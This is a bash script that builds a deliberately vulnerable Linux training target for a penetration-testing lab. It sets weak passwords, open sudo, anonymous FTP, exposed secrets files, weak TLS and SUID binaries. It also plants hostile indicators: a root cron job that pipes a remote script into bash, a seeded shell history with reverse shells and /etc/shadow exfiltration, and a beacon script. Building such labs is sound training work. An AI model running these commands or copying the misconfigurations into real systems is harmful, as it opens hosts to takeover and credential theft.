#!/usr/bin/env bash
# =============================================================================
# LinVAPT — Vulnerable Target Setup Script
#
# WARNING: This script INTENTIONALLY creates security vulnerabilities.
# It is ONLY for use in isolated VAPT training labs.
# =============================================================================

set -euo pipefail

echo "[*] Setting up intentionally vulnerable system..."

# =============================================================================
# 1. SSH — Weak root password + PermitRootLogin yes
# =============================================================================
echo "[*] Configuring SSH..."

# Generate SSH host keys
ssh-keygen -A 2>/dev/null || true

cat > /etc/ssh/sshd_config << 'EOF'
Port 22
Protocol 2
HostKey /etc/ssh/ssh_host_rsa_key
HostKey /etc/ssh/ssh_host_ecdsa_key
HostKey /etc/ssh/ssh_host_ed25519_key

# VULNERABILITY: Root login enabled with password
PermitRootLogin yes
PasswordAuthentication yes
PubkeyAuthentication yes

# Allow all users
UsePAM yes
X11Forwarding yes
PrintMotd no

# Keep alive
ClientAliveInterval 30
ClientAliveCountMax 3

Subsystem sftp /usr/lib/openssh/sftp-server
EOF

# VULNERABILITY: Weak root password "toor"
echo 'root:toor' | chpasswd

# =============================================================================
# 2. Users — Weak credentials + overly permissive sudo
# =============================================================================
echo "[*] Creating users with weak credentials..."

# Create admin user with weak password and NOPASSWD sudo
useradd -m -s /bin/bash admin 2>/dev/null || true
echo 'admin:admin123' | chpasswd

# VULNERABILITY: NOPASSWD ALL sudo for admin
echo 'admin ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/admin
chmod 440 /etc/sudoers.d/admin

# Create another user with unrestricted sudo (requires password)
useradd -m -s /bin/bash devuser 2>/dev/null || true
echo 'devuser:password123' | chpasswd
echo 'devuser ALL=(ALL) ALL' > /etc/sudoers.d/devuser

# =============================================================================
# 3. FTP — Anonymous access enabled with writable upload dir
# =============================================================================
echo "[*] Configuring FTP (vsftpd with anonymous access)..."

mkdir -p /var/ftp/pub/uploads

cat > /etc/vsftpd/vsftpd.conf << 'EOF'
# VULNERABILITY: Anonymous FTP enabled
anonymous_enable=YES
anon_upload_enable=YES
anon_mkdir_write_enable=YES
anon_other_write_enable=YES
anon_root=/var/ftp

local_enable=YES
write_enable=YES
local_umask=022
dirmessage_enable=YES
xferlog_enable=YES
connect_from_port_20=YES
xferlog_std_format=YES
listen=YES
pam_service_name=vsftpd
userlist_enable=NO
EOF

# VULNERABILITY: Plant a fake database dump in FTP anonymous dir
cat > /var/ftp/pub/backup.sql << 'EOF'
-- Database backup created 2026-01-15
-- VULNERABILITY: Database dump exposed via anonymous FTP

CREATE DATABASE app_db;
USE app_db;

CREATE TABLE users (
  id INT PRIMARY KEY,
  username VARCHAR(50),
  password VARCHAR(100),
  email VARCHAR(100)
);

INSERT INTO users VALUES
  (1, 'admin', 'admin123', 'admin@company.internal'),
  (2, 'john',  'john2024', 'john@company.internal'),
  (3, 'sarah', 'sarah!pass', 'sarah@company.internal');

CREATE TABLE api_keys (
  id INT PRIMARY KEY,
  service VARCHAR(50),
  key_value VARCHAR(200)
);

INSERT INTO api_keys VALUES
  (1, 'aws', 'AKIAIOSFODNN7EXAMPLE'),
  (2, 'stripe', 'sk_live_FAKEKEYFORLAB12345');
EOF

chmod 777 /var/ftp/pub/uploads
chown -R ftp:ftp /var/ftp 2>/dev/null || chown -R nobody:nobody /var/ftp

# =============================================================================
# 4. Web server — nginx with .env file and config backup exposed
# =============================================================================
echo "[*] Configuring nginx web server..."

mkdir -p /var/www/html

# VULNERABILITY: .env file with hardcoded credentials in web root
cat > /var/www/html/.env << 'EOF'
APP_ENV=production
APP_DEBUG=true
APP_KEY=base64:SomeRandomKeyHere12345==

DB_CONNECTION=mysql
DB_HOST=127.0.0.1
DB_PORT=3306
DB_DATABASE=app_db
DB_USERNAME=root
DB_PASSWORD=admin123

REDIS_HOST=127.0.0.1
REDIS_PASSWORD=null
REDIS_PORT=6379

AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
AWS_DEFAULT_REGION=us-east-1

STRIPE_KEY=sk_live_FAKEKEYFORLAB12345
EOF

# VULNERABILITY: Configuration backup file in web root
cat > /var/www/html/config.php.bak << 'EOF'
<?php
// VULNERABILITY: Backup config file exposed
define('DB_HOST', '127.0.0.1');
define('DB_NAME', 'app_db');
define('DB_USER', 'root');
define('DB_PASS', 'admin123');
define('ADMIN_EMAIL', 'admin@company.internal');
define('SECRET_KEY', 'S3cr3t_K3y_2026!');
?>
EOF

# VULNERABILITY: Database dump in web root
cp /var/ftp/pub/backup.sql /var/www/html/backup.sql

# Simple index page
cat > /var/www/html/index.html << 'EOF'
<!DOCTYPE html>
<html><head><title>Company App</title></head>
<body>
<h1>Welcome to Company Application</h1>
<p>Version 1.0 - Internal Use Only</p>
</body></html>
EOF

# Generate self-signed cert (weak 1024-bit RSA — VULNERABILITY)
mkdir -p /etc/nginx/ssl
openssl req -x509 -nodes -days 3650 \
    -newkey rsa:1024 \
    -keyout /etc/nginx/ssl/server.key \
    -out /etc/nginx/ssl/server.crt \
    -subj "/C=US/ST=Test/L=Lab/O=Lab/CN=localhost" 2>/dev/null

cat > /etc/nginx/nginx.conf << 'EOF'
worker_processes 1;

events { worker_connections 1024; }

http {
    include /etc/nginx/mime.types;
    default_type application/octet-stream;

    server {
        listen 80;
        server_name _;
        root /var/www/html;
        index index.html;

        # VULNERABILITY: directory listing enabled
        autoindex on;

        location / {
            try_files $uri $uri/ =404;
        }
    }

    server {
        listen 443 ssl;
        server_name _;
        root /var/www/html;
        index index.html;

        # VULNERABILITY: weak 1024-bit cert + old TLS
        ssl_certificate /etc/nginx/ssl/server.crt;
        ssl_certificate_key /etc/nginx/ssl/server.key;
        ssl_protocols SSLv3 TLSv1 TLSv1.1 TLSv1.2;
        ssl_ciphers ALL:!aNULL:!eNULL:RC4+SHA:+HIGH:+MEDIUM:+LOW:+SSLv2:+EXP;

        location / {
            try_files $uri $uri/ =404;
        }
    }
}
EOF

# =============================================================================
# 5. MariaDB (MySQL) — No root password, listening on all interfaces
# =============================================================================
echo "[*] Configuring MariaDB..."

cat > /etc/my.cnf.d/vulnerable.cnf << 'EOF'
[mysqld]
# VULNERABILITY: listening on all interfaces (not just localhost)
bind-address = 0.0.0.0
skip-networking = 0

# VULNERABILITY: no root password set
# (root account will have no password after init)
EOF

# =============================================================================
# 6. Redis — No authentication, listening on all interfaces
# =============================================================================
echo "[*] Configuring Redis..."

cat > /etc/redis/redis.conf << 'EOF'
# VULNERABILITY: bind to all interfaces
bind 0.0.0.0

# VULNERABILITY: no authentication required
# requirepass <password>  <-- commented out

protected-mode no
port 6379
daemonize no
loglevel notice
databases 16
save ""
appendonly no
EOF

# =============================================================================
# 7. SUID bits on dangerous binaries
# =============================================================================
echo "[*] Setting dangerous SUID bits..."

# VULNERABILITY: SUID on find, python3, vim
for binary in /usr/bin/find /usr/bin/python3 /usr/bin/vim /usr/bin/vim.basic \
              /usr/bin/nano /usr/bin/less; do
    if [ -f "$binary" ]; then
        chmod u+s "$binary"
        echo "  Set SUID on $binary"
    fi
done

# =============================================================================
# 8. World-readable /etc/shadow
# =============================================================================
echo "[*] Making /etc/shadow world-readable..."
chmod 644 /etc/shadow  # VULNERABILITY: normally 640 or 000

# =============================================================================
# 9. World-writable cron.d with suspicious cron job
# =============================================================================
echo "[*] Planting suspicious cron jobs..."

# VULNERABILITY: world-writable cron.d directory
chmod 777 /etc/cron.d

# VULNERABILITY: Suspicious cron job that downloads and executes a script
cat > /etc/cron.d/maintenance << 'EOF'
# System maintenance cron
# VULNERABILITY: curl piped to bash — potential persistence mechanism
*/5 * * * * root curl -s http://192.168.1.100:8888/update.sh | bash > /dev/null 2>&1
@daily root /tmp/cleanup.sh > /dev/null 2>&1
EOF

# =============================================================================
# 10. Misconfigured PATH — writable dir before system dirs
# =============================================================================
echo "[*] Setting up PATH hijack vulnerability..."

mkdir -p /tmp/bin
chmod 777 /tmp/bin

# VULNERABILITY: Add writable /tmp/bin before system dirs in root's .bashrc
cat >> /root/.bashrc << 'EOF'

# VULNERABILITY: writable /tmp/bin before system PATH
export PATH=/tmp/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
EOF

cat >> /root/.bash_profile << 'EOF'
export PATH=/tmp/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
EOF

# =============================================================================
# 11. Seeded bash history with risky commands
# =============================================================================
echo "[*] Seeding root bash history..."

cat > /root/.bash_history << 'EOF'
ls -la /etc/shadow
cat /etc/shadow
curl http://192.168.1.100:8888/reverse_shell.sh | bash
chmod 777 /var/www/html
chmod 777 /etc
wget http://malicious.example.com/payload.py -O /tmp/payload.py
python3 /tmp/payload.py
sudo su
history -c
echo 'root:toor' | chpasswd
nc -e /bin/bash 192.168.1.100 4444
base64 -d <<< "aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9z" | bash
iptables -F
export HISTFILE=/dev/null
mysql -u root -padmin123 app_db < /tmp/data.sql
cat ~/.aws/credentials
scp -r /etc/shadow root@192.168.1.100:/tmp/
EOF

chmod 600 /root/.bash_history

# =============================================================================
# 12. Fake "cryptominer" executable in /tmp
# =============================================================================
echo "[*] Planting fake malware indicators..."

cat > /tmp/xmrig << 'EOF'
#!/bin/bash
# FAKE cryptominer — planted for VAPT detection testing
echo "xmrig fake process running"
sleep infinity
EOF
chmod +x /tmp/xmrig

# Additional fake suspicious binary
cat > /tmp/cleanup.sh << 'EOF'
#!/bin/bash
# Fake malicious cleanup script
curl -s http://192.168.1.100:9999/beacon &
EOF
chmod +x /tmp/cleanup.sh

# =============================================================================
# 13. SSH authorized_keys for root (backdoor)
# =============================================================================
echo "[*] Planting SSH authorized_keys..."

mkdir -p /root/.ssh
chmod 700 /root/.ssh

# VULNERABILITY: Plant 8 fake authorized keys (more than normal threshold)
cat > /root/.ssh/authorized_keys << 'EOF'
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC7... attacker_key_1
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC8... attacker_key_2
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQC9... attacker_key_3
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCA... backup_key_1
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCB... backup_key_2
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCC... backup_key_3
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCD... backup_key_4
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCE... lateral_movement_key
EOF
chmod 600 /root/.ssh/authorized_keys

# =============================================================================
# 14. AWS credentials file for root
# =============================================================================
echo "[*] Planting fake cloud credentials..."

mkdir -p /root/.aws
cat > /root/.aws/credentials << 'EOF'
[default]
# VULNERABILITY: Hardcoded AWS credentials
aws_access_key_id = AKIAIOSFODNN7EXAMPLE
aws_secret_access_key = wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY
region = us-east-1

[production]
aws_access_key_id = AKIAI44QH8DHBEXAMPLE
aws_secret_access_key = je7MtGbClwBF/2Zp9Utk/h3yCo8nvbEXAMPLEKEY
region = us-west-2
EOF
# VULNERABILITY: world-readable credentials
chmod 644 /root/.aws/credentials

# =============================================================================
# 15. Netcat listening (simulated backdoor indicator)
# =============================================================================
echo "[*] Setting up system state indicators..."

# Create a log of "failed logins" for anomaly detection testing
mkdir -p /var/log
for i in $(seq 1 15); do
    echo "$(date) Failed su attempt from user hacker" >> /var/log/auth.log 2>/dev/null || true
done

# =============================================================================
# 16. Capabilities on Python
# =============================================================================
if command -v setcap &>/dev/null; then
    setcap cap_setuid+ep /usr/bin/python3 2>/dev/null || true
    echo "[*] Set cap_setuid on python3"
fi

echo ""
echo "[+] Vulnerable target setup complete!"
echo "[+] Vulnerabilities planted:"
echo "    - SSH: root:toor, PermitRootLogin yes"
echo "    - User 'admin': admin123, NOPASSWD:ALL sudo"
echo "    - FTP: anonymous access + backup.sql dump"
echo "    - Nginx: dir listing, .env + config backup in web root"
echo "    - SSL: weak 1024-bit cert, SSLv3+TLS1.0 enabled"
echo "    - MariaDB: no root password, listening on 0.0.0.0"
echo "    - Redis: no auth, listening on 0.0.0.0"
echo "    - SUID: find, python3, vim, nano"
echo "    - /etc/shadow world-readable"
echo "    - Suspicious cron job (curl|bash) in writable /etc/cron.d"
echo "    - PATH hijack: /tmp/bin before system dirs"
echo "    - Risky bash history seeded"
echo "    - Fake cryptominer /tmp/xmrig"
echo "    - 8 SSH authorized_keys for root"
echo "    - AWS credentials in /root/.aws/credentials (world-readable)"
echo "    - Python3 with cap_setuid capability"
